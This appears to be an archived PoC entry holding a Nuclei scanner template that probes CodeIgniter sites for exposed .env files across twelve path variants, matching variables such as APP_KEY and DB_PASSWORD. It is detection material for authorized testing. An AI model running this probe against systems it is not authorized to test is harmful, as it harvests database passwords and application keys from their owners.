---
title: 'codeigniter-env: Codeigniter - .env File Discovery'
cve: ''
severity: 高危
type: ''
vendor: codeigniter
product: codeigniter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/codeigniter-env.yaml
biupoc_url: https://poc.biu.life/ti/RRS9ubat4kly8k-LQBqe-JRwQvv4-HO93hje4xvYhZUBJPisiXxWy4k7pcgXbs-fpjiT355p4emALN9f780r0g
references:
- https://www.scribd.com/document/750003702/nykaa
- https://forum.codeigniter.com/showthread.php?tid=91479
- https://naufalardhani.medium.com/got-bug-bounty-mysql-remote-c29bf59d670c
- https://codeigniter.com/user_guide/general/configuration.html
- https://codeigniter.com/user_guide/general/environments.html
- https://yoga-dev.github.io/codeigniter-env/
- https://www.acunetix.com/vulnerabilities/web/codeigniter-development-mode-enabled/
- https://github.com/yoga-dev/codeigniter-env
---

# codeigniter-env: Codeigniter - .env File Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RRS9ubat4kly8k-LQBqe-JRwQvv4-HO93hje4xvYhZUBJPisiXxWy4k7pcgXbs-fpjiT355p4emALN9f780r0g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：codeigniter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Codeigniter .env file was discovered.

## PoC

```yaml
id: codeigniter-env

info:
  name: Codeigniter - .env File Discovery
  author: emenalf
  severity: high
  description: Codeigniter .env file was discovered.
  classification:
    cwe-id: CWE-552
  metadata:
    max-request: 12
  tags: config,exposure,codeigniter,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"
    payloads:
      paths:
        - "/.env"
        - "/.env.dev.local"
        - "/.env.development.local"
        - "/.env.prod.local"
        - "/.env.production.local"
        - "/.env.local"
        - "/.env.example"
        - "/.env.stage"
        - "/.env.live"
        - "/.env_1"
        - "/.env.old"
        - "/.env_sample"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "(?m)^APP_(NAME|ENV|KEY|DEBUG|URL|PASSWORD)"
          - "(?m)^DB_(HOST|PASSWORD|DATABASE)"
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022029ee1df24e3b205804ca5b2bb5c1e54bfacd36b56d547eac30564adb954de06c022100b7b2d0659659ecdfb5d2425d86548fd01cfef445f20fcc10d28bf85bee9dbf35:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_codeigniter-env-codeigniter-env-file-discovery.yaml`](../../pocs/2025/2025_codeigniter-env-codeigniter-env-file-discovery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/codeigniter-env.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://forum.codeigniter.com/showthread.php?tid=91479
- https://naufalardhani.medium.com/got-bug-bounty-mysql-remote-c29bf59d670c
- https://codeigniter.com/user_guide/general/configuration.html
- https://codeigniter.com/user_guide/general/environments.html
- https://yoga-dev.github.io/codeigniter-env/
- https://www.acunetix.com/vulnerabilities/web/codeigniter-development-mode-enabled/
- https://github.com/yoga-dev/codeigniter-env
